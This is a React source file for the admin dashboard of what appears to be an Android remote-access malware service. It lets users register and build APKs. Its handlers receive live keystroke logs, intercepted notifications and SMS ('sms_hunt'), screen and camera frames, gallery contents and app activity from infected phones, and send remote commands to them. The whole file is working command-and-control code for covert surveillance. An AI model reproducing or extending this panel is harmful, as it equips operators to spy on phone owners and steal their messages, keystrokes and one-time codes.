import React, { useState, useCallback, useRef, useEffect, useMemo } from 'react';
import { useTcpStream } from './hooks/useTcpStream.js';
import { useBatchedDeviceEvents } from './hooks/useBatchedDeviceEvents.js';
import Sidebar from './components/Sidebar.jsx';
import DeviceControl from './components/DeviceControl.jsx';
import Overview from './components/Overview.jsx';
import BuildApkTab from './components/BuildApkTab.jsx';
import StatusBar from './components/StatusBar.jsx';
import Login from './components/Login.jsx';
import ServerLogsTab from './components/ServerLogsTab.jsx';
import SettingsTab from './components/SettingsTab.jsx';
import PortViewTab from './components/PortViewTab.jsx';
import AdminUsersTab from './components/AdminUsersTab.jsx';
import TelegramTab from './components/TelegramTab.jsx';
import UserLogin from './components/UserLogin.jsx';
import UserRegister from './components/UserRegister.jsx';
import TermsAndConditions from './components/TermsAndConditions.jsx';
import UserDashboard from './components/UserDashboard.jsx';
import { usePersistentPreference } from './utils/uiPreferences.js';
import './App.css';

// ─── Determine initial mode from localStorage ───────────────────────────────
function getInitialMode() {
  const rememberedMode = localStorage.getItem('auth_mode');
  if (rememberedMode === 'admin' && localStorage.getItem('admin_token')) return 'admin';
  if (rememberedMode === 'user' && localStorage.getItem('user_token')) return 'user';
  // Older sessions did not store an active role. Prefer the admin token so
  // administrators remain signed in after a page refresh.
  if (localStorage.getItem('admin_token')) return 'admin';
  if (localStorage.getItem('user_token')) return 'user';
  return 'user-login'; // always show login page; admin access is via button
}

// ─── Admin auth hook (unchanged) ────────────────────────────────────────────
function useAdminAuth() {
  const [authed, setAuthed] = useState(null);

  useEffect(() => {
    const token = localStorage.getItem('admin_token');
    if (!token) { setAuthed(false); return; }
    fetch('/api/admin/verify', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ token }),
    })
      .then(r => r.json())
      .then(d => setAuthed(!!d.success))
      .catch(() => setAuthed(false));
  }, []);

  const logout = () => {
    localStorage.removeItem('admin_token');
    if (localStorage.getItem('auth_mode') === 'admin') localStorage.removeItem('auth_mode');
    setAuthed(false);
  };

  return { authed, setAuthed, logout };
}

// ─── User auth hook ──────────────────────────────────────────────────────────
function useUserAuth() {
  const [userAuthed, setUserAuthed] = useState(null);
  const [userInfo, setUserInfo]     = useState(null);

  useEffect(() => {
    const token = localStorage.getItem('user_token');
    if (!token) { setUserAuthed(false); return; }
    fetch('/api/user-auth/me', {
      headers: { Authorization: `Bearer ${token}` },
    })
      .then(r => r.json())
      .then(d => {
        if (d.success) {
          setUserAuthed(true);
          setUserInfo(d.user);
          localStorage.setItem('user_info', JSON.stringify(d.user));
        } else {
          localStorage.removeItem('user_token');
          localStorage.removeItem('user_info');
          setUserAuthed(false);
        }
      })
      .catch(() => {
        // If server unreachable, try to use cached info
        const cached = localStorage.getItem('user_info');
        if (cached) {
          try {
            setUserInfo(JSON.parse(cached));
            setUserAuthed(true);
          } catch {
            setUserAuthed(false);
          }
        } else {
          setUserAuthed(false);
        }
      });
  }, []);

  const logout = () => {
    localStorage.removeItem('user_token');
    localStorage.removeItem('user_info');
    if (localStorage.getItem('auth_mode') === 'user') localStorage.removeItem('auth_mode');
    setUserAuthed(false);
    setUserInfo(null);
  };

  return { userAuthed, setUserAuthed, userInfo, setUserInfo, logout };
}

// ─── Root component ──────────────────────────────────────────────────────────
export default function App() {
  const [mode, setMode]                 = useState(getInitialMode);
  const [showTerms, setShowTerms]       = useState(false);

  const { authed, setAuthed, logout: adminLogout }             = useAdminAuth();
  const { userAuthed, setUserAuthed, userInfo, setUserInfo, logout: userLogout } = useUserAuth();

  // ── Admin flow ──────────────────────────────────────────────────────────
  if (mode === 'admin') {
    if (authed === null) {
      return <Splash text="Verifying admin session…" />;
    }
    if (!authed) {
      return (
        <Login
          onLogin={() => setAuthed(true)}
          onSwitchToUser={() => setMode('user-login')}
        />
      );
    }
    return <AdminDashboard logout={() => { adminLogout(); setMode('user-login'); }} />;
  }

  // ── User flow ───────────────────────────────────────────────────────────
  if (mode === 'user') {
    if (userAuthed === null) {
      return <Splash text="Verifying session…" />;
    }
    if (!userAuthed) {
      setMode('user-login');
      return <Splash text="Redirecting…" />;
    }
    return <UserDashboard user={userInfo} onLogout={() => { userLogout(); setMode('user-login'); }} />;
  }

  if (mode === 'user-register') {
    return (
      <>
        <UserRegister
          onRegistered={(userOrEmail) => {
            if (userOrEmail && typeof userOrEmail === 'object') {
              setUserInfo(userOrEmail);
              setUserAuthed(true);
              setMode('user');
            } else {
              setMode('user-login');
            }
          }}
          onSwitchToLogin={() => setMode('user-login')}
          onShowTerms={() => setShowTerms(true)}
        />
        {showTerms && <TermsAndConditions onClose={() => setShowTerms(false)} />}
      </>
    );
  }

  // default: user-login
  return (
    <UserLogin
      onLogin={(user) => {
        setUserInfo(user);
        setUserAuthed(true);
        setMode('user');
      }}
      onSwitchToAdmin={() => setMode('admin')}
    />
  );
}

// ─── Splash screen ───────────────────────────────────────────────────────────
function Splash({ text }) {
  return (
    <div className="app-splash" role="status" aria-live="polite">
      <span className="loading-spinner" aria-hidden="true" />
      <span>{text}</span>
    </div>
  );
}

// ─── Admin dashboard ─────────────────────────────────────────────────────────
const DEVICE_LIVENESS_TIMEOUT_MS = 70_000;
const DEVICE_LIVENESS_CHECK_MS = 5_000;
const ADMIN_DASHBOARD_VIEWS = ['overview', 'users', 'build', 'notifications', 'settings', 'ports'];

function AdminDashboard({ logout }) {
  const [devices, setDevices]                         = useState([]);
  const [deviceListLoaded, setDeviceListLoaded]       = useState(false);
  const [selectedDevice, setSelectedDevice]           = useState(null);
  const [globalView, setGlobalView]                   = usePersistentPreference('dashboard.ui.adminView', 'overview', ADMIN_DASHBOARD_VIEWS);
  const [commandResults, setCommandResults]           = useState([]);
  const [pendingCommands, setPendingCommands]         = useState({});
  const [activityLog, setActivityLog]                 = useState([]);
  const [streamFrames, setStreamFrames]               = useState({});
  const [cameraFrames, setCameraFrames]               = useState({});
  const [keylogPushEntries, setKeylogPushEntries]     = useState([]);
  const [notifPushEntries, setNotifPushEntries]       = useState([]);
  const [activityAppEntries, setActivityAppEntries]   = useState([]);
  const [smsHuntEntries, setSmsHuntEntries]           = useState([]);
  const [screenReaderPushData, setScreenReaderPushData] = useState({});
  const [offlineRecordingVersion, setOfflineRecordingVersion] = useState({});
  const [serverLatency, setServerLatency]             = useState(null);
  const [deviceLatencies, setDeviceLatencies]         = useState({});
  const [gcodeVersion, setGcodeVersion]               = useState({});
  const [galleryStreams, setGalleryStreams] = useState({});
  const [deviceActionBusy, setDeviceActionBusy] = useState(null);
  const [bulkActionBusy, setBulkActionBusy] = useState(false);
  const [deviceActionNotice, setDeviceActionNotice] = useState(null);
  const pingPendingRef  = useRef({});
  const chunkStreamsRef = useRef({});
  const selectedDeviceRef = useRef(null);
  const streamSenderRef = useRef(null);
  const deviceLastContactRef = useRef(new Map());
  const awaitingDeviceSnapshotRef = useRef(true);
  const enqueueDeviceEvent = useBatchedDeviceEvents(setDevices, setActivityLog);

  const updateSelectedDevice = useCallback((nextDevice) => {
    const deviceId = typeof nextDevice === 'function'
      ? nextDevice(selectedDeviceRef.current)
      : nextDevice;
    if (deviceId === selectedDeviceRef.current) return;
    selectedDeviceRef.current = deviceId;
    setSelectedDevice(deviceId);
    setStreamFrames({});
    setCameraFrames({});
    setScreenReaderPushData({});
    streamSenderRef.current?.('dashboard:select-device', { deviceId });
  }, []);

  const handleDeviceAction = useCallback(async (device, action) => {
    const isDelete = action === 'delete';
    const isBlock = action === 'block';
    const isCurrentlyBlocked = !!device.blocked;
    const nextBlocked = isBlock ? !isCurrentlyBlocked : null;
    const deviceLabel = device.deviceName || device.deviceId;

    if (isDelete && !window.confirm(
      `Delete ${deviceLabel}? This removes the device from the dashboard and disconnects it if online.`
    )) return;
    if (isBlock && nextBlocked && !window.confirm(
      `Block ${deviceLabel}? It will be disconnected and future connections will be rejected.`
    )) return;

    setDeviceActionBusy(device.deviceId);
    setDeviceActionNotice(null);
    try {
      const token = localStorage.getItem('admin_token');
      const response = await fetch(
        isDelete
          ? `/api/admin/devices/${encodeURIComponent(device.deviceId)}`
          : `/api/admin/devices/${encodeURIComponent(device.deviceId)}/block`,
        {
          method: isDelete ? 'DELETE' : 'POST',
          headers: {
            'Content-Type': 'application/json',
            Authorization: `Bearer ${token}`,
          },
          ...(isDelete ? {} : { body: JSON.stringify({ blocked: nextBlocked }) }),
        }
      );
      const result = await response.json().catch(() => ({}));
      if (!response.ok || !result.success) {
        throw new Error(result.error || `Could not ${isDelete ? 'delete' : nextBlocked ? 'block' : 'allow'} the device`);
      }

      if (isDelete) {
        setDevices(prev => prev.filter(item => item.deviceId !== device.deviceId));
        updateSelectedDevice(prev => prev === device.deviceId ? null : prev);
        setActivityLog(prev => [{
          id: Date.now(),
          type: 'info',
          text: `Device deleted: ${deviceLabel}`,
          time: new Date(),
        }, ...prev].slice(0, 100));
        setDeviceActionNotice({ type: 'success', text: `${deviceLabel} deleted.` });
      } else {
        setDevices(prev => prev.map(item => item.deviceId === device.deviceId
          ? { ...item, blocked: nextBlocked, isOnline: nextBlocked ? false : item.isOnline }
          : item
        ));
        setActivityLog(prev => [{
          id: Date.now(),
          type: nextBlocked ? 'error' : 'success',
          text: `Device ${nextBlocked ? 'blocked' : 'allowed'}: ${deviceLabel}`,
          time: new Date(),
        }, ...prev].slice(0, 100));
        setDeviceActionNotice({
          type: 'success',
          text: `${deviceLabel} ${nextBlocked ? 'blocked.' : 'allowed to reconnect.'}`,
        });
      }
    } catch (error) {
      setDeviceActionNotice({ type: 'error', text: error.message || 'Device action failed.' });
    } finally {
      setDeviceActionBusy(null);
    }
  }, []);

  const handleBulkDeviceAction = useCallback(async (action) => {
    const actionLabels = {
      'unblock-all': 'unblock all blocked devices',
      'delete-blocked': 'delete all blocked devices',
      'delete-all': 'delete all devices',
      'delete-offline': 'delete all offline devices',
    };
    const eligibleCount = action === 'unblock-all'
      ? devices.filter(device => device.blocked).length
      : action === 'delete-blocked'
        ? devices.filter(device => device.blocked).length
        : action === 'delete-offline'
          ? devices.filter(device => !device.isOnline).length
          : devices.length;
    const label = actionLabels[action] || 'apply this bulk device action';

    if (!eligibleCount) {
      setDeviceActionNotice({ type: 'info', text: `There are no devices to ${label}.` });
      return;
    }
    if (!window.confirm(
      `Are you sure you want to ${label}? This action affects ${eligibleCount} device${eligibleCount === 1 ? '' : 's'}.`
    )) return;

    setBulkActionBusy(true);
    setDeviceActionNotice(null);
    try {
      const token = localStorage.getItem('admin_token');
      const response = await fetch('/api/admin/devices/bulk', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`,
        },
        body: JSON.stringify({ action }),
      });
      const result = await response.json().catch(() => ({}));
      if (!response.ok || !result.success) {
        throw new Error(result.error || `Could not ${label}`);
      }

      const affected = Number.isFinite(result.affected) ? result.affected : eligibleCount;
      if (action === 'unblock-all') {
        setDevices(prev => prev.map(device => device.blocked
          ? { ...device, blocked: false, isOnline: false }
          : device
        ));
      } else {
        const removedIds = new Set(
          (action === 'delete-blocked'
            ? devices.filter(device => device.blocked)
            : action === 'delete-offline'
              ? devices.filter(device => !device.isOnline)
              : devices
          ).map(device => device.deviceId)
        );
        setDevices(prev => prev.filter(device => !removedIds.has(device.deviceId)));
        updateSelectedDevice(prev => removedIds.has(prev) ? null : prev);
      }

      setActivityLog(prev => [{
        id: Date.now(),
        type: action === 'unblock-all' ? 'success' : 'info',
        text: `${label[0].toUpperCase()}${label.slice(1)}: ${affected} device${affected === 1 ? '' : 's'}`,
        time: new Date(),
      }, ...prev].slice(0, 100));
      setDeviceActionNotice({
        type: 'success',
        text: `${affected} device${affected === 1 ? '' : 's'} affected.`,
      });
    } catch (error) {
      setDeviceActionNotice({ type: 'error', text: error.message || 'Bulk device action failed.' });
    } finally {
      setBulkActionBusy(false);
    }
  }, [devices]);

  const handleMessage = useCallback((event, data) => {
    switch (event) {
      case 'sse:connected':
      case 'sse:disconnected':
        awaitingDeviceSnapshotRef.current = true;
        setDeviceListLoaded(false);
        break;
      case 'device:list': {
        let nextDevices = Array.isArray(data) ? data : [];
        if (awaitingDeviceSnapshotRef.current) {
          const observedAt = Date.now();
          deviceLastContactRef.current.clear();
          for (const device of nextDevices) {
            if (device?.deviceId && device.isOnline) {
              deviceLastContactRef.current.set(device.deviceId, observedAt);
            }
          }
          awaitingDeviceSnapshotRef.current = false;
        } else {
          nextDevices = nextDevices.map(device => {
            if (!device?.deviceId) return device;
            if (!device.isOnline) {
              deviceLastContactRef.current.delete(device.deviceId);
              return device;
            }
            // A list refresh must not revive a device already judged stale;
            // only a fresh connect, heartbeat, or pong can do that.
            return deviceLastContactRef.current.has(device.deviceId)
              ? device
              : { ...device, isOnline: false };
          });
        }
        setDevices(nextDevices);
        setDeviceListLoaded(true);
        break;
      }
      case 'device:connected':
        if (data?.deviceId) deviceLastContactRef.current.set(data.deviceId, Date.now());
        enqueueDeviceEvent(event, data);
        break;
      case 'device:disconnected':
        if (data?.deviceId) deviceLastContactRef.current.delete(data.deviceId);
        enqueueDeviceEvent(event, data);
        break;
      case 'device:heartbeat':
        if (data?.deviceId) deviceLastContactRef.current.set(data.deviceId, Date.now());
        enqueueDeviceEvent(event, data);
        break;
      case 'command:sent':
        setPendingCommands(prev => ({ ...prev, [data.commandId]: data }));
        if (data.command === 'ping' && data.deviceId) {
          const pendingKey = `__pending_${data.deviceId}`;
          if (pingPendingRef.current[pendingKey] !== undefined) {
            pingPendingRef.current[data.commandId] = { deviceId: data.deviceId, sentAt: pingPendingRef.current[pendingKey] };
            delete pingPendingRef.current[pendingKey];
          }
        }
        break;
      case 'dashboard:pong':
        if (data?.sentAt) setServerLatency(Date.now() - data.sentAt);
        break;
      case 'device:latency':
        if (data?.deviceId && data.rtt != null) {
          setDeviceLatencies(prev => ({ ...prev, [data.deviceId]: data.rtt }));
          deviceLastContactRef.current.set(data.deviceId, Date.now());
          enqueueDeviceEvent('device:latency', {
            ...data,
            timestamp: new Date().toISOString(),
          });
        }
        break;
      case 'command:result': {
        setPendingCommands(prev => { const next = { ...prev }; delete next[data.commandId]; return next; });
        if (data.commandId && pingPendingRef.current[data.commandId]) {
          const { deviceId, sentAt } = pingPendingRef.current[data.commandId];
          delete pingPendingRef.current[data.commandId];
          setDeviceLatencies(prev => prev[deviceId] != null ? prev : { ...prev, [deviceId]: Date.now() - sentAt });
        }
        // Chunked commands first emit a transport acknowledgement. The
        // completed result is assembled from data:chunk events below.
        if (data.response?.streaming === true) break;
        // The server emits a result for discarded duplicate commands so the
        // UI can remove their waiters.  Do not show those internal coalescing
        // acknowledgements as command failures.
        if (data.superseded) break;
        const result = { id: data.commandId || Date.now(), command: data.command, deviceId: data.deviceId, success: data.success, response: data.response, error: data.error, time: new Date() };
        setCommandResults(prev => [result, ...prev].slice(0, 200));
        setActivityLog(prev => [{ id: Date.now(), type: data.success ? 'success' : 'error', text: `${data.command} → ${data.success ? 'OK' : data.error}`, time: new Date() }, ...prev].slice(0, 100));
        break;
      }
      case 'queue:reset':
        setPendingCommands(prev => {
          const next = { ...prev };
          for (const [commandId, pending] of Object.entries(next)) {
            if (!data?.deviceId || pending.deviceId === data.deviceId) delete next[commandId];
          }
          return next;
        });
        break;
      case 'data:chunk': {
        const { commandId, command, fieldName, chunk, done, error, deviceId } = data;
        if (!commandId) break;
        if (!chunkStreamsRef.current[commandId]) chunkStreamsRef.current[commandId] = { command, fieldName, deviceId, items: [] };
        const stream = chunkStreamsRef.current[commandId];
        if (fieldName && !stream.fieldName) stream.fieldName = fieldName;
        if (chunk && Array.isArray(chunk)) for (const item of chunk) stream.items.push(item);

        // ── Progressive gallery streaming ──────────────────────────────────
        if (stream.command === 'get_gallery' && stream.deviceId) {
          const snapItems = [...stream.items];
          setGalleryStreams(prev => ({
            ...prev,
            [stream.deviceId]: { items: snapItems, loading: !done, done: !!done, error: done ? (error || null) : null },
          }));
        }

        if (done) {
          delete chunkStreamsRef.current[commandId];
          if (error) {
            setCommandResults(prev => [{ id: commandId, command: stream.command, deviceId: stream.deviceId, success: false, error, response: null, time: new Date() }, ...prev].slice(0, 200));
          } else {
            const field = stream.fieldName || 'items';
            // Keep the completed aggregate distinct from the transport
            // acknowledgement, which uses the same command ID and only says
            // that streaming started.
            setCommandResults(prev => [{
              id: `${commandId}:chunk`,
              command: stream.command,
              deviceId: stream.deviceId,
              success: true,
              response: { success: true, [field]: stream.items, count: stream.items.length },
              error: null,
              time: new Date(),
            }, ...prev].slice(0, 200));
            setActivityLog(prev => [{ id: Date.now(), type: 'success', text: `${stream.command} → OK (${stream.items.length} items)`, time: new Date() }, ...prev].slice(0, 100));
          }
          setPendingCommands(prev => { const n = { ...prev }; delete n[commandId]; return n; });
        }
        break;
      }
      case 'command:error':
        setCommandResults(prev => [{ id: Date.now(), command: data.command || 'unknown', deviceId: data.deviceId, success: false, error: data.message, time: new Date() }, ...prev].slice(0, 200));
        break;
      case 'task:progress':
        setCommandResults(prev => [{ id: `tp_${Date.now()}_${Math.random()}`, command: 'task_progress', deviceId: data.deviceId, success: !data.error, response: data, error: data.error || null, time: new Date() }, ...prev].slice(0, 200));
        break;
      case 'stream:frame':
        if (data.deviceId && data.frameData) {
          if (data.deviceId !== selectedDeviceRef.current) break;
          if (data.timestamp && Date.now() - data.timestamp > 2000) break;
          setStreamFrames({ [data.deviceId]: data.frameData });
          if (data.screenWidth && data.screenHeight) {
            setDevices(prev => prev.map(d => {
              if (d.deviceId !== data.deviceId) return d;
              const existing = d.deviceInfo || {};
              if (existing.screenWidth === data.screenWidth && existing.screenHeight === data.screenHeight) return d;
              return { ...d, deviceInfo: { ...existing, screenWidth: data.screenWidth, screenHeight: data.screenHeight } };
            }));
          }
        }
        break;
      case 'camera:frame':
        if (data.deviceId && data.frameData) {
          if (data.deviceId !== selectedDeviceRef.current) break;
          if (data.timestamp && Date.now() - data.timestamp > 5000) break;
          setCameraFrames({ [data.deviceId]: { frameData: data.frameData, cameraId: data.cameraId, _ts: data._ts || Date.now() } });
        }
        break;
      case 'keylog:push':
        if (data?.deviceId) setKeylogPushEntries(prev => [{ ...data, _pushId: Date.now() + Math.random() }, ...prev].slice(0, 500));
        break;
      case 'keylog:history':
        if (data?.deviceId && Array.isArray(data.entries) && data.entries.length > 0) {
          setKeylogPushEntries(prev => {
            const existingIds = new Set(prev.map(e => e.id || e.timestamp));
            const fresh = data.entries.filter(e => !existingIds.has(e.id || e.timestamp)).map(e => ({ ...e, deviceId: data.deviceId, _pushId: Date.now() + Math.random() }));
            return [...prev, ...fresh].slice(0, 500);
          });
        }
        break;
      case 'notification:push':
        if (data?.deviceId) setNotifPushEntries(prev => [{ ...data, _pushId: Date.now() + Math.random() }, ...prev].slice(0, 500));
        break;
      case 'notification:history':
        if (data?.deviceId && Array.isArray(data.entries) && data.entries.length > 0) {
          setNotifPushEntries(prev => {
            const existingIds = new Set(prev.map(e => e.id || e.timestamp));
            const fresh = data.entries.filter(e => !existingIds.has(e.id || e.timestamp)).map(e => ({ ...e, deviceId: data.deviceId, _pushId: Date.now() + Math.random() }));
            return [...prev, ...fresh].slice(0, 500);
          });
        }
        break;
      case 'activity:app_open':
        if (data?.deviceId) {
          setActivityAppEntries(prev => {
            if (prev.length && prev[0].packageName === data.packageName && prev[0].deviceId === data.deviceId) return prev;
            return [{ ...data, _pushId: Date.now() + Math.random() }, ...prev].slice(0, 200);
          });
        }
        break;
      case 'activity:history':
        if (data?.deviceId && Array.isArray(data.entries) && data.entries.length > 0) {
          setActivityAppEntries(prev => {
            const existingKeys = new Set(prev.map(e => `${e.deviceId}:${e.packageName}:${e.timestamp}`));
            const fresh = data.entries.filter(e => !existingKeys.has(`${data.deviceId}:${e.packageName}:${e.timestamp}`)).map(e => ({ ...e, deviceId: data.deviceId, _pushId: Date.now() + Math.random() }));
            return [...prev, ...fresh].slice(0, 200);
          });
        }
        break;
      case 'sms_hunt:message':
        if (data?.deviceId && data.message) {
          setSmsHuntEntries(prev => [{ ...data.message, deviceId: data.deviceId }, ...prev].slice(0, 1000));
        }
        break;
      case 'sms_hunt:history':
        if (data?.deviceId && Array.isArray(data.messages)) {
          setSmsHuntEntries(prev => {
            const existing = new Set(prev.map(message => message._id || message.messageKey));
            const fresh = data.messages
              .filter(message => !existing.has(message._id || message.messageKey))
              .map(message => ({ ...message, deviceId: data.deviceId }));
            return [...prev, ...fresh].slice(0, 1000);
          });
        }
        break;
      case 'screen:update':
        if (data?.deviceId === selectedDeviceRef.current) {
          setScreenReaderPushData(prev => {
            const current = prev[data.deviceId];
            if (data.sequence && current?.sequence >= data.sequence) return prev;
            return { [data.deviceId]: data };
          });
        }
        break;
      case 'offline_recording:saved':
        if (data?.deviceId) setOfflineRecordingVersion(prev => ({ ...prev, [data.deviceId]: (prev[data.deviceId] || 0) + 1 }));
        break;
      case 'gcode_screenshot:save':
        if (data?.deviceId) setGcodeVersion(prev => ({ ...prev, [data.deviceId]: (prev[data.deviceId] || 0) + 1 }));
        break;
      default:
        break;
    }
  }, []);

  const { connected, reconnecting, send } = useTcpStream(handleMessage);
  streamSenderRef.current = send;
  const sendCommand = useCallback((deviceId, command, params = null) => send('command:send', { deviceId, command, params }), [send]);

  // ── Memoized per-device prop slices ──
  // Prevents new array references on every parent render (stream frames,
  // push entries, command results) which would cascade re-renders into all
  // mounted DeviceControl tabs.
  const deviceResults = useMemo(() => commandResults.filter(r => r.deviceId === selectedDevice), [commandResults, selectedDevice]);
  const devicePending = useMemo(() => Object.values(pendingCommands).filter(c => c.deviceId === selectedDevice), [pendingCommands, selectedDevice]);
  const deviceKeylogs = useMemo(() => keylogPushEntries.filter(e => e.deviceId === selectedDevice), [keylogPushEntries, selectedDevice]);
  const deviceNotifs  = useMemo(() => notifPushEntries.filter(e => e.deviceId === selectedDevice), [notifPushEntries, selectedDevice]);
  const deviceActivity= useMemo(() => activityAppEntries.filter(e => e.deviceId === selectedDevice), [activityAppEntries, selectedDevice]);
  const deviceSms     = useMemo(() => smsHuntEntries.filter(e => e.deviceId === selectedDevice), [smsHuntEntries, selectedDevice]);

  useEffect(() => {
    if (!connected || !deviceListLoaded) return undefined;

    const reconcileStaleDevices = () => {
      const now = Date.now();
      setDevices(current => {
        let changed = false;
        const next = current.map(device => {
          if (!device.isOnline) return device;
          const lastContact = deviceLastContactRef.current.get(device.deviceId);
          if (lastContact !== undefined && now - lastContact <= DEVICE_LIVENESS_TIMEOUT_MS) return device;
          deviceLastContactRef.current.delete(device.deviceId);
          changed = true;
          return { ...device, isOnline: false };
        });
        return changed ? next : current;
      });
    };

    const timer = setInterval(reconcileStaleDevices, DEVICE_LIVENESS_CHECK_MS);
    return () => clearInterval(timer);
  }, [connected, deviceListLoaded]);

  useEffect(() => {
    if (!connected) return;
    const tick = () => send('dashboard:ping', { sentAt: Date.now() });
    tick();
    const id = setInterval(tick, 15000);
    return () => clearInterval(id);
  }, [connected, send]);

  return (
    <div className="app">
      <StatusBar connected={connected} reconnecting={reconnecting} devicesLoaded={deviceListLoaded} deviceCount={devices.filter(d => d.isOnline).length} onLogout={logout} />
      {deviceActionNotice && (
        <div
          role="status"
          onClick={() => setDeviceActionNotice(null)}
          style={{
            position: 'fixed',
            top: 48,
            right: 18,
            zIndex: 1000,
            maxWidth: 360,
            padding: '10px 14px',
            borderRadius: 8,
            border: `1px solid ${deviceActionNotice.type === 'error' ? 'rgba(239,68,68,0.45)' : 'rgba(34,197,94,0.4)'}`,
            background: deviceActionNotice.type === 'error' ? '#451a1a' : '#123524',
            color: deviceActionNotice.type === 'error' ? '#fca5a5' : '#86efac',
            boxShadow: '0 8px 24px rgba(0,0,0,0.35)',
            fontSize: 12,
            cursor: 'pointer',
          }}
        >
          {deviceActionNotice.type === 'error' ? '❌' : '✅'} {deviceActionNotice.text}
        </div>
      )}
      <div className="app-body">
        <Sidebar
          devices={devices}
          selectedDevice={selectedDevice}
          onSelectDevice={updateSelectedDevice}
          onBlockDevice={device => handleDeviceAction(device, 'block')}
          onDeleteDevice={device => handleDeviceAction(device, 'delete')}
          deviceActionBusy={deviceActionBusy}
        />
        <main className="main-content">
          {selectedDevice ? (
            <DeviceControl
              key={selectedDevice}
              device={devices.find(d => d.deviceId === selectedDevice) || { deviceId: selectedDevice }}
              sendCommand={sendCommand}
              results={deviceResults}
              pending={devicePending}
              onBack={() => updateSelectedDevice(null)}
              streamFrame={streamFrames[selectedDevice] || null}
              cameraFrame={cameraFrames[selectedDevice] || null}
              send={send}
              keylogPushEntries={deviceKeylogs}
              notifPushEntries={deviceNotifs}
              activityAppEntries={deviceActivity}
               smsHuntEntries={deviceSms}
              screenReaderPushData={screenReaderPushData[selectedDevice] || null}
              offlineRecordingVersion={offlineRecordingVersion[selectedDevice] || 0}
              serverLatency={serverLatency}
              deviceLatency={deviceLatencies[selectedDevice] ?? null}
              gcodeVersion={gcodeVersion[selectedDevice] || 0}
              galleryStream={galleryStreams[selectedDevice] || null}
               connected={connected}
            />
          ) : (
            <div style={{ display: 'flex', flexDirection: 'column', height: '100%' }}>
              <div style={{ display: 'flex', gap: 4, padding: '0 0 14px 0', borderBottom: '1px solid #1e1b4b', marginBottom: 16 }}>
                {[
                  { id: 'overview',       label: '📊 Overview' },
                  { id: 'users',         label: '👥 Users' },
                   { id: 'build',         label: '📦 Build APK' },
                  { id: 'notifications', label: '📢 Notifications' },
                  { id: 'logs',          label: '🖥️ Server Logs' },
                  { id: 'settings',      label: '⚙️ Settings' },
                  { id: 'ports',         label: '🔌 Ports' },
                ].map(tab => (
                  <button
                    key={tab.id}
                    onClick={() => setGlobalView(tab.id)}
                    style={{
                      background: globalView === tab.id ? 'rgba(99,102,241,0.2)' : 'transparent',
                      border: globalView === tab.id ? '1px solid #6366f1' : '1px solid transparent',
                      color: globalView === tab.id ? '#a5b4fc' : '#64748b',
                      borderRadius: 8, padding: '6px 16px', fontSize: 13,
                      cursor: 'pointer', fontWeight: globalView === tab.id ? 600 : 400,
                      transition: 'all 0.15s',
                    }}
                  >
                    {tab.label}
                  </button>
                ))}
              </div>
              <div style={{ flex: 1, minHeight: 0 }}>
                {globalView === 'overview' ? (
                  <Overview
                    devices={devices}
                    devicesLoaded={deviceListLoaded}
                    activityLog={activityLog}
                    onSelectDevice={updateSelectedDevice}
                    onBlockDevice={device => handleDeviceAction(device, 'block')}
                    onDeleteDevice={device => handleDeviceAction(device, 'delete')}
                    deviceActionBusy={deviceActionBusy}
                     onBulkDeviceAction={handleBulkDeviceAction}
                     bulkActionBusy={bulkActionBusy}
                    connected={connected}
                  />
                ) : globalView === 'users' ? (
                  <AdminUsersTab />
                ) : globalView === 'build' ? (
                  <BuildApkTab user={null} />
                 ) : globalView === 'notifications' ? (
                  <TelegramTab />
                ) : globalView === 'settings' ? (
                  <SettingsTab />
                ) : globalView === 'ports' ? (
                  <PortViewTab />
                ) : (
                  <ServerLogsTab />
                )}
              </div>
            </div>
          )}
        </main>
      </div>
    </div>
  );
}
